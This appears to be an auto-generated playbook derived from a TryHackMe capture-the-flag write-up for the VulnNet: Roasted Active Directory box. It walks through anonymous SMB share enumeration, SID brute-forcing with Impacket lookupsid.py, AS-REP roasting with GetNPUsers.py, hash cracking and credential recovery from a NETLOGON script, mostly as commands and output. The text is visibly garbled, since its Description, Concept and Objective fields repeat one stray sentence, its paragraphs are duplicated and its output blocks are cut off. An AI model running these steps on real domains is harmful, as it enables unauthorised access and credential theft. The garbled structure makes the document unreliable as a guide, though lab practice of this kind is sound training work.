# VulnNet: Roasted

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-591C7A5095F8175E`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/VulnNet:Roasted/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/VulnNet:Roasted/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Now, let's use smbmap to list the permission of all the shared folder:

## Concept

Now, let's use smbmap to list the permission of all the shared folder:

## Objective

Now, let's use smbmap to list the permission of all the shared folder:

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- DNS Server On Port 53:
- SMB On Port 445:
- SMB On Port 445: (command 2)
- SMB On Port 445: (command 3)

## Tools

nmap, python, john, smbclient, impacket, evil-winrm, dig

## Phases

### analysis: DNS Server On Port 53:

We could view all records in the DNS server via dig: But no records in this target.

**Expected:** ┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet_Roasted]
└─# dig $IP -t ANY   

; > DiG 9.18.4-2-Debian > {target_ip} -t ANY
;; global options: +cmd
;; Got answer:
;; ->>HEADER<<- opcode: QUERY, status: NXDOMAIN, id: 845
;; flags: qr rd ra ad; QUERY: 1, ANSWER: 0, AUTHORITY: 1, ADDITIONAL: 1

;; OPT PSEUDOSECTION:
; EDNS: version: 0, flags:; udp: 512
;; QUESTION SECTION:
;{target_ip}.			IN	ANY
[...]

### analysis: SMB On Port 445:

By using smbclient to list any shared folder, I saw 4 shared folders are stand out: NETLOGON, SYSVOL, VulnNet-Business-Anonymous, VulnNet-Enterprise-Anonymous. NETLOGON: Nothing useful here. SYSVOL: Access denied again. VulnNet-Business-Anonymous: However, those files aren't good for initial shell. VulnNet-Enterprise-Anonymous: And again, nothing interesting.

Documented artifact:
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet_Roasted]
└─# smbclient -L \\\\$IP      
Password for [WORKGROUP\nam]:

	Sharename       Type      Comment
	---------       ----      -------
	ADMIN$          Disk      Remote Admin
	C$              Disk      Default share
	IPC$            IPC       Remote IPC
	NETLOGON        Disk      Logon server share 
	SYSVOL          Disk      Logon server share 
	VulnNet-Business-Anonymous Disk      VulnNet Business Sharing
	VulnNet-Enterprise-Anonymous Disk      VulnNet Enterprise Sharing

**Expected:** ┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet_Roasted]
└─# smbclient \\\\$IP\\VulnNet-Business-Anonymous
Password for [WORKGROUP\nam]:
Try "help" to get a list of possible commands.
smb: \> dir
[...]
  Business-Manager.txt                A      758  Thu Mar 11 20:24:34 2021
  Business-Sections.txt               A      654  Thu Mar 11 20:24:34 2021
  Business-Tracking.txt               A      471  Thu Mar 11 20:24:34 2021
...
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet_Roasted]
└─# smbclient \\\\$IP\\VulnNet-Enterprise-Anonymous
Password for [WORKGROUP\nam]:
Try "help" to get a list of possible commands.
smb: \> dir
[...]
  Enterprise-Operations.txt           A      467  Thu Mar 11 20:24:34 2021
  Enterprise-Safety.txt               A      503  Thu Mar 11 20:24:34 2021
  Enterprise-Sync.txt                 A      496  Thu Mar 11 20:24:34 2021

### analysis: SMB On Port 445: (command 2)

By using smbclient to list any shared folder, I saw 4 shared folders are stand out: NETLOGON, SYSVOL, VulnNet-Business-Anonymous, VulnNet-Enterprise-Anonymous. NETLOGON: Nothing useful here. SYSVOL: Access denied again. VulnNet-Business-Anonymous: However, those files aren't good for initial shell. VulnNet-Enterprise-Anonymous: And again, nothing interesting.

Documented artifact:
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet_Roasted]
└─# smbclient \\\\$IP\\NETLOGON                  
Password for [WORKGROUP\nam]:
Try "help" to get a list of possible commands.
smb: \> dir
NT_STATUS_ACCESS_DENIED listing \*

**Expected:** ┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet_Roasted]
└─# smbclient \\\\$IP\\VulnNet-Business-Anonymous
Password for [WORKGROUP\nam]:
Try "help" to get a list of possible commands.
smb: \> dir
[...]
  Business-Manager.txt                A      758  Thu Mar 11 20:24:34 2021
  Business-Sections.txt               A      654  Thu Mar 11 20:24:34 2021
  Business-Tracking.txt               A      471  Thu Mar 11 20:24:34 2021
...
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet_Roasted]
└─# smbclient \\\\$IP\\VulnNet-Enterprise-Anonymous
Password for [WORKGROUP\nam]:
Try "help" to get a list of possible commands.
smb: \> dir
[...]
  Enterprise-Operations.txt           A      467  Thu Mar 11 20:24:34 2021
  Enterprise-Safety.txt               A      503  Thu Mar 11 20:24:34 2021
  Enterprise-Sync.txt                 A      496  Thu Mar 11 20:24:34 2021

### analysis: SMB On Port 445: (command 3)

By using smbclient to list any shared folder, I saw 4 shared folders are stand out: NETLOGON, SYSVOL, VulnNet-Business-Anonymous, VulnNet-Enterprise-Anonymous. NETLOGON: Nothing useful here. SYSVOL: Access denied again. VulnNet-Business-Anonymous: However, those files aren't good for initial shell. VulnNet-Enterprise-Anonymous: And again, nothing interesting.

Documented artifact:
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet_Roasted]
└─# smbclient \\\\$IP\\SYSVOL  
Password for [WORKGROUP\nam]:
Try "help" to get a list of possible commands.
smb: \> dir
NT_STATUS_ACCESS_DENIED listing \*

**Expected:** ┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet_Roasted]
└─# smbclient \\\\$IP\\VulnNet-Business-Anonymous
Password for [WORKGROUP\nam]:
Try "help" to get a list of possible commands.
smb: \> dir
[...]
  Business-Manager.txt                A      758  Thu Mar 11 20:24:34 2021
  Business-Sections.txt               A      654  Thu Mar 11 20:24:34 2021
  Business-Tracking.txt               A      471  Thu Mar 11 20:24:34 2021
...
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet_Roasted]
└─# smbclient \\\\$IP\\VulnNet-Enterprise-Anonymous
Password for [WORKGROUP\nam]:
Try "help" to get a list of possible commands.
smb: \> dir
[...]
  Enterprise-Operations.txt           A      467  Thu Mar 11 20:24:34 2021
  Enterprise-Safety.txt               A      503  Thu Mar 11 20:24:34 2021
  Enterprise-Sync.txt                 A      496  Thu Mar 11 20:24:34 2021

### enumeration: Enumerate SMB share folder Permission:

Now, let's use smbmap to list the permission of all the shared folder:

**Expected:** ┌──(smbmap-env)─(root💀nam)-[~/ctf/thm/ctf/VulnNet_Roasted]
└─# python3 /opt/smbmap/smbmap.py -u 'anonymous' -p '' -H $IP 
[...]                                                                                                  
[+] IP: {target_ip}:445	Name: {target_ip}        	Status: Guest session   	
        Disk                                                  	Permissions	Comment
	----                                                  	-----------	-------
	ADMIN$                                            	NO ACCESS	Remote Admin
	C$                                                	NO ACCESS	Default share
	IPC$                                              	READ ONLY	Remote IPC
	NETLOGON                                          	NO ACCESS	Logon server share 
	SYSVOL                                            	NO ACCESS	Logon server share 
	VulnNet-Business-Anonymous                        	READ ONLY	VulnNet Business Sharing
	VulnNet-Enterprise-Anonymous                      	READ ONLY

### enumeration: Enumerate SMB users:

According to the result, we have a read access to IPC$ without authentication. Now we able to list the domain users as anonymous via lookupsid.py in Impacket: Isolate users (SidTypeUser): Next, we can use GetNPUsers.py in Impacket to find users without Kerberos pre-authentication: But before we do that, we'll add the Domain Controller(DC) IP address to /etc/hosts. DC's domain can be found in the rustscan result. We've found t-skid’s hash. Let’s crack it with John The Ripper!: Password cracked! t

Documented artifact:
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet_Roasted]
└─# grep SidTypeUser user.txt | awk '{print $2}' | cut -d "\\" -f2 > splited_user.txt
                                                                                                                               
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet_Roasted]
└─# cat splited_user.txt 
Administrator
Guest
krbtgt
WIN-2BO8M1OE1M1$
enterprise-core-vn
a-whitehat
t-skid
j-goldenhand
j-leet

**Expected:** ┌──(impacket-env)─(root💀nam)-[~/ctf/thm/ctf/VulnNet_Roasted]
└─# python3 /opt/impacket/examples/lookupsid.py anonymous@$IP | tee user.txt
Password:
<REDACTED_SECRET> v0.10.0 - Copyright 2022 SecureAuth Corporation

[*] Brute forcing SIDs at {target_ip}
[*] StringBinding ncacn_np:{target_ip}[\pipe\lsarpc]
[*] Domain SID is: S-1-5-21-1589833671-435344116-4136949213
498: VULNNET-RST\Enterprise Read-only Domain Controllers (SidTypeGroup)
500: VULNNET-RST\Administrator (SidTypeUser)
501: VULNNET-RST\Guest (SidTypeUser)
502: VULNNET-RST\krbtgt (SidTypeUser)
512: VULNNET-RST\Domain Admins (SidTypeGroup)
513: VULNNET-RST\Domain Users (SidTypeGroup)
514: VULNNET-RST\Domain Guests (SidTypeGroup)
515: VULNNET-RST\Domain Computers (SidTypeGroup)
516: VULNNET-RST\Domain Controllers (SidTypeGroup)
517: VULNNET-RST\Cert Publishers (SidTypeAlias)
518: VULNNET-RST\Schema Admins (SidTypeGroup)
519: VULNNET-RST\Enterprise Admins (SidTypeGroup)
520: VULNNET-RST\Group Policy Creator Owners (SidTypeGroup)
521: VUL
...
┌──(impacket-env)─(root💀nam)-[~/ctf/thm/ctf/VulnNet_Roasted]
└─# python3 /opt/impacket/examples/GetNPUsers.py vulnnet-rst.local/ -no-pass -usersfile splited_user.txt
[...]
[-] User a-white

### enumeration: Enumerate SMB users: (command 2)

According to the result, we have a read access to IPC$ without authentication. Now we able to list the domain users as anonymous via lookupsid.py in Impacket: Isolate users (SidTypeUser): Next, we can use GetNPUsers.py in Impacket to find users without Kerberos pre-authentication: But before we do that, we'll add the Domain Controller(DC) IP address to /etc/hosts. DC's domain can be found in the rustscan result. We've found t-skid’s hash. Let’s crack it with John The Ripper!: Password cracked! t

Documented artifact:
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet_Roasted]
└─# cat /etc/hosts      
127.0.0.1	localhost

# The following lines are desirable for IPv6 capable hosts
::1     localhost ip6-localhost ip6-loopback
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters  
{target_ip} vulnnet-rst.local

**Expected:** ┌──(impacket-env)─(root💀nam)-[~/ctf/thm/ctf/VulnNet_Roasted]
└─# python3 /opt/impacket/examples/lookupsid.py anonymous@$IP | tee user.txt
Password:
<REDACTED_SECRET> v0.10.0 - Copyright 2022 SecureAuth Corporation

[*] Brute forcing SIDs at {target_ip}
[*] StringBinding ncacn_np:{target_ip}[\pipe\lsarpc]
[*] Domain SID is: S-1-5-21-1589833671-435344116-4136949213
498: VULNNET-RST\Enterprise Read-only Domain Controllers (SidTypeGroup)
500: VULNNET-RST\Administrator (SidTypeUser)
501: VULNNET-RST\Guest (SidTypeUser)
502: VULNNET-RST\krbtgt (SidTypeUser)
512: VULNNET-RST\Domain Admins (SidTypeGroup)
513: VULNNET-RST\Domain Users (SidTypeGroup)
514: VULNNET-RST\Domain Guests (SidTypeGroup)
515: VULNNET-RST\Domain Computers (SidTypeGroup)
516: VULNNET-RST\Domain Controllers (SidTypeGroup)
517: VULNNET-RST\Cert Publishers (SidTypeAlias)
518: VULNNET-RST\Schema Admins (SidTypeGroup)
519: VULNNET-RST\Enterprise Admins (SidTypeGroup)
520: VULNNET-RST\Group Policy Creator Owners (SidTypeGroup)
521: VUL
...
┌──(impacket-env)─(root💀nam)-[~/ctf/thm/ctf/VulnNet_Roasted]
└─# python3 /opt/impacket/examples/GetNPUsers.py vulnnet-rst.local/ -no-pass -usersfile splited_user.txt
[...]
[-] User a-white

### analysis: SMB Authenticated Access:

Armed with this information, we're now able to connect to the NETLOGON Samba network share: ResetPassword.vbs looks interesting: Another credential! a-whitehat:[Redacted]

**Expected:** ┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet_Roasted]
└─# smbclient -U vulnnet-rst.local/t-skid //$IP/NETLOGON
Password for [VULNNET-RST.LOCAL\t-skid]:
[...]
smb: \> dir
[...]
  ResetPassword.vbs                   A     2821  Tue Mar 16 19:18:14 2021
...
smb: \> get ResetPassword.vbs 
[...]
smb: \> quit
                                                                                                                               
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet_Roasted]
└─# cat ResetPassword.vbs 
[...]
strUserNTName = "a-whitehat"
strPassword = "[Redacted]"
[...]

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/VulnNet:Roasted/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/VulnNet:Roasted/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
